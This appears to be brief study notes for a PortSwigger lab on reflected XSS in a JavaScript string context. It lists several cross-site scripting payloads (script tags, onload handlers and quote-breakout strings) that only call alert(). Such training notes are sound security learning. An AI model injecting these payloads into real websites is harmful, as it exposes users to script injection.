**Common Attack Commands**

Reflected XSS into a Javscript

https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded

<b>spide</b>

"><script>alert(22)</script>//

"onload=alert(3)>

';alert(22);//

<script>alert(22)</script>

'${alert(22)}

***

x = 'someone\\'s name'

\';alert(22);//


